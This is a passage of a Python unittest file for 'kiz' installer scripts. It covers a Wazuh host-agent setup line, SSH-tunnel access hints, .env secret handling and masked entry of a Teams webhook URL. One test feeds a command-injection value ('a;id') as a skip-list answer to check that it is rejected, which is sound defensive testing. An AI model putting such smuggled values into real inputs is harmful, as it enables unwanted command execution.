        self.assertIn("kiz is up", r.stdout)
        self.assertNotIn("\033[", r.stdout + r.stderr)   # not a terminal: no color codes in logs

class InstallHostAgentTest(unittest.TestCase):
    """scripts/install-host-agent.sh: kiz never runs sudo; it shows the user the command to run."""

    AGENT_VARS = ("WAZUH_REPO_KEY_FPR=0DCFCA5547B19D2A6099506096B3EE5F29111145"
                  " BETTERLEAKS_VERSION=1.9.0 BETTERLEAKS_SHA256_LINUX_X64=" + "a" * 64 + " BETTERLEAKS_SHA256_LINUX_ARM64=" +
                  "b" * 64 + " KIZ_SECRETS_SKIP=.env.prd" + ' KIZ_AGENT_GZ="$(gzip -9nc scripts/kiz-agent | base64 -w0)"'
                  ' KIZ_BL_CONFIG_GZ="$(gzip -9nc config/betterleaks.toml | base64 -w0)"')

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "scripts").mkdir()
        shutil.copy(REPO / "scripts" / "install-host-agent.sh", self.root / "scripts" / "install-host-agent.sh")
        copy_ui_lib(self.root)
        (self.root / "versions.env").write_text(ScanHostSaysWhatItCannotCheckTest.BETTERLEAKS)
        # kiz-core's answer: the files config/kiz.toml skips (SKIP_FAIL=1: kiz-core does not run)
        (self.root / "kiz").write_text('#!/usr/bin/env bash\n[[ "$*" == "core secrets-skip" ]] || exit 9\n'
                                       '[[ -n "${SKIP_FAIL:-}" ]] && exit 1\nprintf "${SKIP_ANSWER:-.env.prd\\nsecrets-skip: complete\\n}"\n')
        (self.root / "kiz").chmod(0o755)
        (self.root / "bin").mkdir()
        sudo = self.root / "bin" / "sudo"
        sudo.write_text('#!/usr/bin/env bash\necho "sudo $*" >> "$(dirname "$0")/../sudo.log"\n')
        sudo.chmod(0o755)

    def run_it(self, **env):
        env = {**{k: v for k, v in os.environ.items() if k != "KIZ_HOST_AGENT"},
               "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "WAZUH_VERSION": "4.14.9",
               "KIZ_ENROLL_WAIT": "0", **env}
        return subprocess.run([str(self.root / "scripts" / "install-host-agent.sh")], capture_output=True,
                              text=True, env=env, stdin=subprocess.DEVNULL, cwd=tempfile.gettempdir(), timeout=30)

    def sudo_calls(self):
        log = self.root / "sudo.log"
        return log.read_text().splitlines() if log.exists() else []

    def test_recommends_it_with_the_reason_and_the_command_but_never_runs_sudo(self):
        for env in ({}, {"KIZ_HOST_AGENT": "yes"}):
            r = self.run_it(**env)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual(self.sudo_calls(), [])
            self.assertIn("Recommended", r.stdout)
            self.assertIn("every server kiz watches", r.stdout)
            self.assertLessEqual(len([l for l in r.stdout.splitlines() if l.strip()]), 3)   # why, and the command
            # kiz server's own key goes through a pipe: never on the screen or in an argument
            self.assertIn(f"cd {self.root} && ./kiz agent-key --print wazuh kiz-server | "
                          "sudo env WAZUH_VERSION=4.14.9 WAZUH_MANAGER=127.0.0.1 WAZUH_AGENT_NAME=kiz-server "
                          f"KIZ_WATCH={self.root} {self.AGENT_VARS} bash scripts/wazuh-agent-setup.sh", r.stdout)   # watch kiz's files too

    def test_line_prints_the_command_alone(self):
        # what ./kiz update shows when kiz server's own agent needs its line again
        r = subprocess.run([str(self.root / "scripts" / "install-host-agent.sh"), "--line"], capture_output=True,
                           text=True, env={**os.environ, "WAZUH_VERSION": "4.14.9"}, cwd=tempfile.gettempdir(), timeout=30)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout, f"cd {self.root} && ./kiz agent-key --print wazuh kiz-server | "
                                   "sudo env WAZUH_VERSION=4.14.9 WAZUH_MANAGER=127.0.0.1 WAZUH_AGENT_NAME=kiz-server "
                                   f"KIZ_WATCH={self.root} {self.AGENT_VARS} bash scripts/wazuh-agent-setup.sh\n")

    def test_a_pinned_value_the_server_would_refuse_stops_before_a_line_is_printed(self):
        for name, bad in (("BETTERLEAKS_SHA256_LINUX_ARM64", "dead"), ("BETTERLEAKS_VERSION", "1.9"),
                          ("BETTERLEAKS_SHA256_LINUX_X64", "A" * 64)):
            with self.subTest(name=name):
                text = ScanHostSaysWhatItCannotCheckTest.BETTERLEAKS
                (self.root / "versions.env").write_text(re.sub(rf"^{name}=.*$", f"{name}={bad}", text, flags=re.M))
                r = subprocess.run([str(self.root / "scripts" / "install-host-agent.sh"), "--line"], capture_output=True,
                                   text=True, env={**os.environ, "WAZUH_VERSION": "4.14.9"}, timeout=30)
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual(r.stdout, "")
                self.assertIn(f"{name} in versions.env", r.stderr)

    def test_without_kiz_cores_skip_list_the_line_skips_only_env_and_says_so(self):
        for env in ({"SKIP_FAIL": "1"}, {"SKIP_ANSWER": ".env.prd\\n"}, {"SKIP_ANSWER": "a;id\\nsecrets-skip: complete\\n"}):
            with self.subTest(env=env):
                r = subprocess.run([str(self.root / "scripts" / "install-host-agent.sh"), "--line"], capture_output=True,
                                   text=True, env={**os.environ, "WAZUH_VERSION": "4.14.9", **env}, timeout=30)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn(" KIZ_SECRETS_SKIP= ", r.stdout)
                self.assertIn("could not get the files to skip from kiz-core", r.stderr)
                self.assertIn("./kiz update", r.stderr)

    def test_the_line_gives_the_setup_the_kiz_agent_and_betterleaks_settings_of_this_kiz_folder(self):
        # run as the user runs it on kiz server: the kiz agent and the settings are read in the kiz folder
        import base64, gzip
        (self.root / "scripts" / "kiz-agent").write_text("#!/bin/bash\nKIZ_SUMS=''\n")
        (self.root / "config").mkdir()
        (self.root / "config" / "betterleaks.toml").write_text("[extend]\n")
        (self.root / "kiz").write_text('#!/usr/bin/env bash\n[[ "$1" == core ]] && { echo "secrets-skip: complete"; exit 0; }\necho key\n')
        (self.root / "kiz").chmod(0o755)
        (self.root / "bin" / "sudo").write_text('#!/usr/bin/env bash\n[[ "$1" == env ]] && shift\n'
                                                'while [[ "$1" == *=* ]]; do printf "%s\\n" "$1"; shift; done '
                                                '> "$(dirname "$0")/../sudo.env"\n')
        line = subprocess.run([str(self.root / "scripts" / "install-host-agent.sh"), "--line"], capture_output=True,
                              text=True, env={**os.environ, "WAZUH_VERSION": "4.14.9"}, timeout=30).stdout
        r = subprocess.run(["bash", "-c", line], capture_output=True, text=True, timeout=30,
                           env={**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}"})
        self.assertEqual(r.returncode, 0, r.stderr)
        env = dict(l.split("=", 1) for l in (self.root / "sudo.env").read_text().splitlines())
        self.assertEqual(gzip.decompress(base64.b64decode(env["KIZ_AGENT_GZ"])), b"#!/bin/bash\nKIZ_SUMS=''\n")
        self.assertEqual(gzip.decompress(base64.b64decode(env["KIZ_BL_CONFIG_GZ"])), b"[extend]\n")
        self.assertEqual((env["BETTERLEAKS_VERSION"], env["BETTERLEAKS_SHA256_LINUX_X64"], env["BETTERLEAKS_SHA256_LINUX_ARM64"]),
                         ("1.9.0", "a" * 64, "b" * 64))
        (self.root / "versions.env").write_text(ScanHostSaysWhatItCannotCheckTest.REPO_KEYS + "BETTERLEAKS_VERSION=1.9.1\nBETTERLEAKS_SHA256_LINUX_X64=" + "c" * 64 +
                                                "\nBETTERLEAKS_SHA256_LINUX_ARM64=" + "d" * 64 + "\n")
        line = subprocess.run([str(self.root / "scripts" / "install-host-agent.sh"), "--line"], capture_output=True,
                              text=True, env={**os.environ, "WAZUH_VERSION": "4.14.9", "BETTERLEAKS_VERSION": "9.9.9"}).stdout
        self.assertIn("BETTERLEAKS_VERSION=1.9.1 BETTERLEAKS_SHA256_LINUX_X64=" + "c" * 64, line)


class InstallHostAgentColorTest(InstallHostAgentTest):
    def test_recommended_and_the_command_stand_out(self):
        r = self.run_it(CLICOLOR_FORCE="1")
        self.assertIn(f"{YELLOW}Recommended:", r.stdout)
        self.assertIn(f"{CYAN}cd ", r.stdout)


class AccessHintTest(unittest.TestCase):
    """scripts/access-hint.sh: how to open the screens from the user's PC, filled in for this server."""

    TUNNEL = "-L 5490:127.0.0.1:5490 -L 5491:127.0.0.1:5491 -L 5492:127.0.0.1:5492"

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "scripts").mkdir()
        shutil.copy(REPO / "scripts" / "access-hint.sh", self.root / "scripts" / "access-hint.sh")
        copy_ui_lib(self.root)
        self.proc = self.root / "proc"
        self.proc.mkdir()
        (self.proc / "version").write_text("Linux version 6.8.0-49-generic (buildd@lcy02-amd64-103)\n")
        (self.root / "bin").mkdir()
        self.stub("hostname", "echo kiz01.example.internal")
        # curl on kiz server: the dashboard answers unless DASHBOARD=down
        self.stub("curl", '[[ "$DASHBOARD" == down ]] && exit 7; [[ "$*" == *":${LISTEN:-5490}/healthz"* ]] || exit 7')   # -o /dev/null: prints nothing

    def stub(self, name, body):
        (self.root / "bin" / name).write_text(f"#!/usr/bin/env bash\n{body}\n")
        (self.root / "bin" / name).chmod(0o755)

    def on_wsl(self):
        (self.proc / "version").write_text("Linux version 6.18.54.1-microsoft-standard-WSL2\n")

    def run_it(self, *args, **kw):
        env = {**{k: v for k, v in os.environ.items() if k not in ("SSH_CONNECTION", "SSH_CLIENT")},
               # no real Windows commands (/mnt/c/... on WSL): each test stubs what Windows answers
               "PATH": ":".join([str(self.root / "bin")] + [d for d in os.environ["PATH"].split(":")
                                                             if not d.startswith("/mnt/")]),
               "USER": "alice", "KIZ_PROC": str(self.proc), "KIZ_HEALTH_WAIT": "0", **kw}
        if "DISPLAY" not in kw:
            env.pop("DISPLAY", None)
        env.pop("WAYLAND_DISPLAY", None)
        return subprocess.run([str(self.root / "scripts" / "access-hint.sh"), *args], capture_output=True, text=True,
                              env=env, cwd=tempfile.gettempdir(), timeout=30)

    def test_over_ssh_the_command_is_filled_in_with_the_address_the_user_came_in_on(self):
        r = self.run_it(SSH_CONNECTION="192.0.2.10 50514 198.51.100.7 22")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(f"ssh {self.TUNNEL} alice@198.51.100.7\n", r.stdout)
        self.assertNotIn("<", r.stdout)            # nothing left to fill in

    def test_a_non_standard_ssh_port_is_kept(self):
        r = self.run_it(SSH_CONNECTION="192.0.2.10 50514 198.51.100.7 2222")
        self.assertIn(f"ssh -p 2222 {self.TUNNEL} alice@198.51.100.7\n", r.stdout)
        self.assertIn("      Port 2222\n", r.stdout)

    def test_over_ssh_a_ssh_config_block_is_given_to_copy_as_is(self):
        # 2026-11-15, the user: "put it there instead" left the ~/.ssh/config lines to write by hand
        r = self.run_it(SSH_CONNECTION="192.0.2.10 50514 198.51.100.7 22")
        self.assertEqual(r.returncode, 0, r.stderr)
        block = ("      Host kiz\n"
                 "        HostName 198.51.100.7\n"
                 "        User alice\n"
                 "        ExitOnForwardFailure yes\n"
                 "        LocalForward 127.0.0.1:5490 127.0.0.1:5490\n"
                 "        LocalForward 127.0.0.1:5491 127.0.0.1:5491\n"
                 "        LocalForward 127.0.0.1:5492 127.0.0.1:5492\n")
        self.assertIn(block, r.stdout)
        self.assertIn("      ssh kiz\n", r.stdout)
        self.assertNotIn("Port ", r.stdout)                          # 22: nothing to say
        self.assertNotIn("is how you reached", r.stdout)
        self.assertNotIn("own network", r.stdout)                    # a public address: copy as is

    def test_the_words_around_the_commands_are_short(self):
        # 2026-11-15, the user: the explanation was long; say where and what, like other tools do
        r = self.run_it(SSH_CONNECTION="192.0.2.10 50514 198.51.100.7 22")
        self.assertIn("  To open the screens from your PC, add this to ~/.ssh/config on your PC:\n", r.stdout)
        self.assertIn("  Then run this on your PC and open http://localhost:5490 (Ctrl+C closes it):\n", r.stdout)
        self.assertIn("  Or, without ~/.ssh/config:\n", r.stdout)
        for long in ("listen on this server's localhost only", "keeps an SSH tunnel open", "copy it as it is",
                     "this one line does the same"):
            self.assertNotIn(long, r.stdout)

    def test_a_private_address_says_the_pc_may_need_another(self):
        # the development EC2: SSH_CONNECTION holds its VPC address, which the PC does not reach
        r = self.run_it(SSH_CONNECTION="192.0.2.10 50514 172.31.0.10 22")
        self.assertIn("        HostName 172.31.0.10\n", r.stdout)
        self.assertIn("172.31.0.10 is this server's address on its own network", r.stdout)

    def test_on_wsl_windows_is_checked_and_then_only_the_url_is_shown(self):
        self.on_wsl()
        self.stub("curl.exe", "printf 200")   # Windows' own curl reaches localhost:5490
        r = self.run_it()
        self.assertEqual(r.stdout.strip(), "http://localhost:5490")   # checked: nothing else to say

    def test_on_wsl_when_windows_cannot_reach_it_says_how_to_fix(self):
        self.on_wsl()
        self.stub("curl.exe", "printf 000")
        r = self.run_it()
        self.assertIn("localhostForwarding=true", r.stdout)
        self.assertIn("wsl --shutdown", r.stdout)

    def test_on_wsl_without_windows_commands_it_says_it_could_not_check(self):
        self.on_wsl()
        r = self.run_it()
        self.assertIn("http://localhost:5490", r.stdout)
        self.assertIn("not checked", r.stdout)
        self.assertNotIn("ssh -L", r.stdout)

    def test_a_desktop_session_opens_it_in_the_browser_here(self):
        r = self.run_it(DISPLAY=":0")
        self.assertEqual(r.stdout.strip(), "http://localhost:5490")

    def test_install_already_shows_the_urls_so_a_reachable_one_is_not_repeated(self):
        self.on_wsl()
        self.stub("curl.exe", "printf 200")
        self.assertEqual(self.run_it("--urls-shown").stdout, "")
        self.assertEqual(self.run_it("--urls-shown", DISPLAY=":0").stdout, "")
        r = self.run_it("--urls-shown", SSH_CONNECTION="192.0.2.10 50514 198.51.100.7 22")
        self.assertIn(f"ssh {self.TUNNEL} alice@198.51.100.7\n", r.stdout)     # how to reach them still shown

    def test_a_dashboard_that_does_not_answer_is_reported_instead_of_a_tunnel(self):
        r = self.run_it(DASHBOARD="down", SSH_CONNECTION="192.0.2.10 50514 198.51.100.7 22")
        self.assertIn("does not answer", r.stdout)
        self.assertIn("./kiz logs kiz-dashboard", r.stdout)
        self.assertNotIn("ssh -L", r.stdout)

    def test_the_ports_set_in_env_are_checked_and_tunnelled(self):
        (self.root / ".env").write_text("KIZ_DASHBOARD_PORT=9090\nKIZ_ZABBIX_WEB_PORT=9080\nKIZ_WAZUH_WEB_PORT=9443\n")
        r = self.run_it(LISTEN="9090", SSH_CONNECTION="192.0.2.10 50514 198.51.100.7 22")
        self.assertIn("ssh -L 9090:127.0.0.1:9090 -L 9080:127.0.0.1:9080 -L 9443:127.0.0.1:9443 alice@198.51.100.7\n",
                      r.stdout)
        self.assertIn("http://localhost:9090", r.stdout)
        self.assertNotIn("5490", r.stdout)
        self.assertIn("        LocalForward 127.0.0.1:9443 127.0.0.1:9443\n", r.stdout)

    def test_otherwise_the_host_name_is_used_and_it_says_what_to_put_there(self):
        r = self.run_it()
        self.assertIn(f"ssh {self.TUNNEL} alice@kiz01.example.internal\n", r.stdout)
        self.assertIn("        HostName kiz01.example.internal\n", r.stdout)
        self.assertIn("the name you use to log in to this server with ssh", r.stdout)


class EnvSetTest(unittest.TestCase):
    """scripts/lib/env.sh env_set: the one way scripts change .env (every value in it is a secret)."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "scripts" / "lib").mkdir(parents=True)
        shutil.copy(REPO / "scripts" / "lib" / "env.sh", self.root / "scripts" / "lib" / "env.sh")
        self.dotenv = self.root / ".env"

    def env_set(self, name, value, path=None):
        env = {**os.environ, "PATH": f"{path}:{os.environ['PATH']}" if path else os.environ["PATH"]}
        return subprocess.run(["bash", "-c", 'source scripts/lib/env.sh; env_set "$1" "$2"', "-", name, value],
                              cwd=self.root, capture_output=True, text=True, env=env, timeout=30)

    def env_get(self, name, default=""):
        return subprocess.run(["bash", "-c", 'source scripts/lib/env.sh; env_get "$1" "$2"', "-", name, default],
                              cwd=self.root, capture_output=True, text=True, timeout=30).stdout.rstrip("\n")

    def test_env_get_reads_a_quoted_value_as_compose_does(self):
        # a value quoted by hand: Compose (--env-file) takes it without the quotes, so kiz must too
        self.dotenv.write_text("A='x y'\nB=\"v=1\"\nC='half\nD=it's\nE=plain\nF=''\n")
        self.assertEqual(self.env_get("A"), "x y")
        self.assertEqual(self.env_get("B"), "v=1")
        self.assertEqual(self.env_get("C"), "'half")      # no pair: as written
        self.assertEqual(self.env_get("D"), "it's")
        self.assertEqual(self.env_get("E"), "plain")
        self.assertEqual(self.env_get("F", "dflt"), "dflt")  # empty: the default
        self.assertEqual(self.env_get("G", "dflt"), "dflt")

    def test_a_file_without_a_last_newline_keeps_its_last_value(self):
        self.dotenv.write_text("ZBX_DB_PASSWORD=abc")   # edited by hand, no newline at the end
        self.env_set("TEAMS_SEC_URL", "https://example.invalid/t")
        self.assertEqual(self.dotenv.read_text().splitlines(), ["ZBX_DB_PASSWORD=abc", "TEAMS_SEC_URL=https://example.invalid/t"])

    def test_an_existing_line_is_replaced_in_place(self):
        self.dotenv.write_text("A=1\nTEAMS_SEC_URL=\nB=2\n")
        self.env_set("TEAMS_SEC_URL", "https://example.invalid/t")
        self.assertEqual(self.dotenv.read_text(), "A=1\nTEAMS_SEC_URL=https://example.invalid/t\nB=2\n")
        self.assertEqual(self.dotenv.stat().st_mode & 0o777, 0o600)

    def test_a_failed_write_leaves_the_file_and_no_copy_of_it(self):
        self.dotenv.write_text("A=1\n")
        bindir = self.root / "bin"
        bindir.mkdir()
        (bindir / "mv").write_text("#!/usr/bin/env bash\nexit 1\n")
        (bindir / "mv").chmod(0o755)
        r = self.env_set("B", "2", path=bindir)
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(self.dotenv.read_text(), "A=1\n")
        self.assertEqual(list(self.root.glob(".env.*")), [])

    def test_a_linked_env_is_refused_rather_than_replaced(self):
        # mv would replace the link with a file: the secrets would then live in two places
        real = self.root / "secrets.env"
        real.write_text("A=1\n")
        self.dotenv.symlink_to(real)
        r = self.env_set("B", "2")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("link", r.stderr)
        self.assertTrue(self.dotenv.is_symlink())
        self.assertEqual(real.read_text(), "A=1\n")

    def test_names_are_checked(self):
        self.dotenv.write_text("")
        r = self.env_set("bad name", "x")
        self.assertNotEqual(r.returncode, 0)

    def test_scripts_that_change_env_use_it(self):
        for name in ["install-notify.sh", "notify-set-teams-url.sh", "share.sh"]:
            with self.subTest(name):
                text = (REPO / "scripts" / name).read_text()
                self.assertIn("source scripts/lib/env.sh", text)
                self.assertNotIn("mktemp", text)


class InstallNotifyTest(unittest.TestCase):
    """scripts/install-notify.sh: ./kiz install asks for the Teams URL; notifications can be skipped."""

    URL = "https://example.invalid/workflows/abc?sig=SECRETSIG"

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "scripts").mkdir()
        shutil.copy(REPO / "scripts" / "install-notify.sh", self.root / "scripts" / "install-notify.sh")
        copy_ui_lib(self.root)
        self.dotenv = self.root / ".env"
        self.dotenv.write_text("ZBX_DB_PASSWORD=x\n")

    def run_it(self, url=None):
        env = {k: v for k, v in os.environ.items() if k != "TEAMS_SEC_URL"}
        if url is not None:
            env["TEAMS_SEC_URL"] = url
        # stdin is not a terminal here: nobody can be asked
        return subprocess.run([str(self.root / "scripts" / "install-notify.sh")], capture_output=True, text=True,
                              env=env, stdin=subprocess.DEVNULL, cwd=tempfile.gettempdir(), timeout=30)

    def teams_lines(self):
        return [line for line in self.dotenv.read_text().splitlines() if line.startswith("TEAMS_SEC_URL=")]

    def test_url_from_the_environment_is_saved_without_showing_it(self):
        r = self.run_it(self.URL)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.teams_lines(), [f"TEAMS_SEC_URL={self.URL}"])
        self.assertNotIn("SECRETSIG", r.stdout + r.stderr)
        self.assertIn("https://example.invalid/…", r.stdout)
        self.assertEqual(self.dotenv.stat().st_mode & 0o777, 0o600)

    def test_no_url_skips_notifications_and_says_how_to_set_them_later(self):
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.teams_lines(), ["TEAMS_SEC_URL="])
        self.assertIn("./kiz notify set-teams-url", r.stdout)

    def test_a_skipped_url_is_replaced_on_the_next_install(self):
        self.run_it()
        r = self.run_it(self.URL)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.teams_lines(), [f"TEAMS_SEC_URL={self.URL}"])

    def test_a_saved_url_is_kept(self):
        self.dotenv.write_text("TEAMS_SEC_URL=https://example.invalid/old\n")
        r = self.run_it(self.URL)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.teams_lines(), ["TEAMS_SEC_URL=https://example.invalid/old"])

    def test_a_failed_save_leaves_no_copy_of_the_secrets(self):
        bindir = self.root / "bin"
        bindir.mkdir()
        (bindir / "mv").write_text("#!/usr/bin/env bash\nexit 1\n")
        (bindir / "mv").chmod(0o755)
        env = {**{k: v for k, v in os.environ.items() if k != "TEAMS_SEC_URL"},
               "PATH": f"{bindir}:{os.environ['PATH']}", "TEAMS_SEC_URL": self.URL}
        r = subprocess.run([str(self.root / "scripts" / "install-notify.sh")], capture_output=True, text=True,
                           env=env, stdin=subprocess.DEVNULL, timeout=30)
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(list(self.root.glob(".env.*")), [])

    def test_a_url_that_is_not_https_is_refused(self):
        r = self.run_it("http://example.invalid/x")
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(self.teams_lines(), [])


class NotifySetTeamsUrlTest(unittest.TestCase):
    """./kiz notify set-teams-url (scripts/notify-set-teams-url.sh TEAMS_SEC_URL): the user types the Teams URL
    on a terminal, masked; kiz keeps it in .env and, when kiz server runs, applies it and sends a test."""

    URL = "https://example.invalid/workflows/abc?sig=SECRETSIG"

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "kiz server"   # a space: commands kiz shows must still copy whole
        (self.root / "scripts").mkdir(parents=True)
        shutil.copy(REPO / "scripts" / "notify-set-teams-url.sh", self.root / "scripts" / "notify-set-teams-url.sh")
        copy_ui_lib(self.root)
        self.dotenv = self.root / ".env"
        self.dotenv.write_text("ZBX_DB_PASSWORD=x\nTEAMS_SEC_URL=https://example.invalid/old\nOTHER=y\n")
        self.dotenv.chmod(0o600)
        # ./kiz and docker: what the script asks of kiz server, written down (not in self.root: a test may make that
        # folder read-only)
        logs = tempfile.TemporaryDirectory()
        self.addCleanup(logs.cleanup)
        self.calls = Path(logs.name) / "calls"
        # a step named in KIZ_FAIL fails, as kiz server's would (its own message on stderr)
        (self.root / "kiz").write_text(f'#!/usr/bin/env bash\necho "kiz $*" >> {self.calls}\n'
                                       '[[ "$*" == "${KIZ_FAIL:-}" ]] && { echo "kiz: $* failed here" >&2; exit 1; }\n'
                                       'exit 0\n')
        (self.root / "kiz").chmod(0o755)
        self.bin = self.root / "bin"
        self.bin.mkdir()
        (self.bin / "docker").write_text('#!/usr/bin/env bash\n'
                                         '[[ "$*" == "compose ls -q" && -n "${KIZ_NO_DOCKER:-}" ]] && '
                                         '{ echo "permission denied while trying to connect to the docker API" >&2; exit 1; }\n'
                                         '[[ "$*" == "compose ls -q" ]] && { echo other; [[ -n "${KIZ_RUNNING:-}" ]] && echo kiz; }\n'
                                         'exit 0\n')
        (self.bin / "docker").chmod(0o755)

    def type_in(self, keys, var="TEAMS_SEC_URL", running=False, end="enter", fail=None, env=None):
        """Run the script on a terminal and type keys one at a time, each when the script reads it (the terminal
        is out of line mode then); a key may be a whole pasted value. (exit code, what the terminal showed, whether
        the terminal was as before at the end)."""
        import pty
        import select
        import termios
        extra = env
        env = {"PATH": f"{self.bin}:{os.environ['PATH']}", "HOME": str(self.root), "TERM": "dumb"}
        if running:
            env["KIZ_RUNNING"] = "1"
        if fail:
            env["KIZ_FAIL"] = fail
        env.update(extra or {})
        # not in self.root: a test may make that folder read-only
        tty = tempfile.TemporaryDirectory()
        self.addCleanup(tty.cleanup)
        before, after = Path(tty.name) / "stty-before", Path(tty.name) / "stty-after"
        pid, fd = pty.fork()
        if pid == 0:
            os.chdir(tempfile.gettempdir())
            # a user's terminal delivers Ctrl-C; a test run started in the background ignores it, and bash cannot
            # trap a signal ignored when it starts
            signal.signal(signal.SIGINT, signal.SIG_DFL)
            # the user's shell reads the terminal's settings once the script is over
            os.execve("/bin/bash", ["bash", "-c", 'stty -a > "$3"; "$1" "$2"; rc=$?; stty -a > "$4"; exit $rc', "-",
                                    str(self.root / "scripts" / "notify-set-teams-url.sh"), var, str(before),
                                    str(after)], env)
        shown = b""

        def read_for(seconds):
            nonlocal shown
            end = time.time() + seconds
            while time.time() < end:
                if not select.select([fd], [], [], 0.05)[0]:
                    continue
                try:
                    chunk = os.read(fd, 4096)
                except OSError:
                    return
                if not chunk:
                    return
                shown += chunk

        def reading():   # bash's read -n1 takes the terminal out of line mode while it waits
            for _ in range(200):
                if not termios.tcgetattr(fd)[3] & termios.ICANON:
                    return
                time.sleep(0.01)
            self.fail(f"the script did not read: {shown!r}")
        try:
            while f"{var}: ".encode() not in shown:
                if not select.select([fd], [], [], 10)[0]:
                    self.fail(f"no prompt: {shown!r}")
                shown += os.read(fd, 1024)
            for k in keys:
                reading()
                os.write(fd, k.encode())
                read_for(0.02)
            reading()
            if end == "term":   # stopped by kill: TERM goes to the script, not to the shell that started it
                script = subprocess.run(["pgrep", "-P", str(pid)], capture_output=True, text=True, check=True)
                os.kill(int(script.stdout.split()[0]), signal.SIGTERM)
            else:
                os.write(fd, {"enter": b"\n", "ctrl-c": b"\x03"}[end])
            read_for(5)
        finally:
            done, status = os.waitpid(pid, os.WNOHANG)
            for _ in range(50):
                if done:
                    break
                time.sleep(0.1)
                done, status = os.waitpid(pid, os.WNOHANG)
            if not done:
                os.kill(pid, signal.SIGKILL)
                _, status = os.waitpid(pid, 0)
        echo_back = after.exists() and after.read_text() == before.read_text()
        return os.waitstatus_to_exitcode(status), shown.decode(errors="replace"), echo_back

    @staticmethod
    def plain(shown):
        """What the terminal showed, without colours."""
        return re.sub(r"\x1b\[[0-9;]*m", "", shown)

    def said(self, shown):
        """What the terminal showed, as words: one space between words."""
        return " ".join(self.plain(shown).split())

    def teams_lines(self):
        return [line for line in self.dotenv.read_text().splitlines() if line.startswith("TEAMS_SEC_URL=")]

    def called(self):
        return [c.strip() for c in self.calls.read_text().splitlines()] if self.calls.exists() else []

    def test_the_typed_url_replaces_the_old_one_and_is_never_shown(self):
        rc, shown, _ = self.type_in(self.URL)
        self.assertEqual(rc, 0, shown)
        self.assertEqual(self.dotenv.read_text(),
                         f"ZBX_DB_PASSWORD=x\nTEAMS_SEC_URL={self.URL}\nOTHER=y\n")   # the rest of .env kept
        self.assertEqual(self.dotenv.stat().st_mode & 0o777, 0o600)
        self.assertNotIn("SECRETSIG", shown)
        self.assertNotIn("workflows", shown)
        # one star a character up to 40, then "…"; then the host and the length to check against
        self.assertIn("TEAMS_SEC_URL: " + "*" * 40 + "…", shown)
        self.assertNotIn("*" * 41, shown)
        self.assertIn(f"Received: https://example.invalid/… ({len(self.URL)} characters)", shown)
        self.assertIn("Updated TEAMS_SEC_URL in .env", shown)
        self.assertEqual(self.called(), [])   # kiz server is not running here: nothing to apply

    def test_when_kiz_server_is_not_running_it_says_the_new_url_is_not_used_yet_and_how_to_use_it(self):
        rc, shown, _ = self.type_in(self.URL)
        self.assertEqual(rc, 0, shown)   # the URL is saved: that part is done
        said = self.said(shown)
        told = ("kiz server is not running here, so nothing uses the new URL yet. Start kiz server with it, then send "
                "a test: ./kiz update ./kiz notify test")
        self.assertIn(told, said)
        self.assertLess(said.index("Updated TEAMS_SEC_URL in .env"), said.index(told))
        self.assertEqual(self.called(), [])
        self.assertEqual(self.teams_lines(), [f"TEAMS_SEC_URL={self.URL}"])

    def test_when_docker_does_not_answer_it_says_the_new_url_may_not_be_used_yet(self):
        # e.g. the user is not in the docker group: kiz server may well be running
        rc, shown, _ = self.type_in(self.URL, running=True, env={"KIZ_NO_DOCKER": "1"})
        self.assertEqual(rc, 1, shown)
        said = self.said(shown)
        told = ("ERROR: Docker did not say whether kiz server runs (see above), so nothing may use the new URL yet. "
                "Apply it with: ./kiz update")
        self.assertIn(told, said)
        self.assertLess(said.index("permission denied while trying to connect"), said.index(told))
        self.assertNotIn("is not running here", said)
        self.assertEqual(self.called(), [])
        self.assertEqual(self.teams_lines(), [f"TEAMS_SEC_URL={self.URL}"])   # saved; only the apply is unknown

    def test_when_kiz_server_runs_it_is_not_told_to_start(self):
        rc, shown, _ = self.type_in(self.URL, running=True)
        self.assertEqual(rc, 0, shown)
        self.assertNotIn("is not running here", shown)
        self.assertNotIn("./kiz update", shown)

    def test_a_pasted_teams_url_arrives_whole(self):
        # pasted: the whole value in one write, with what Teams puts in its URLs (& and %)
        url = "https://prod-00.example.invalid:443/workflows/abc/triggers/manual/paths/invoke" \
              "?api-version=2016-06-01&sp=%2Ftriggers%2Fmanual%2Frun&sv=1.0&sig=SECRETSIG"
        rc, shown, echo_back = self.type_in([url])
        self.assertEqual(rc, 0, shown)
        self.assertEqual(self.teams_lines(), [f"TEAMS_SEC_URL={url}"])
        self.assertIn(f"Received: https://prod-00.example.invalid:443/… ({len(url)} characters)", shown)
        self.assertNotIn("SECRETSIG", shown)
        self.assertTrue(echo_back)

    def test_env_as_a_link_is_left_alone_and_the_user_is_told(self):
        real = self.root / "env-real"
        real.write_text(self.dotenv.read_text())
        self.dotenv.unlink()
        self.dotenv.symlink_to(real)
        before = real.read_text()
        rc, shown, _ = self.type_in(self.URL)
        self.assertEqual(rc, 1, shown)
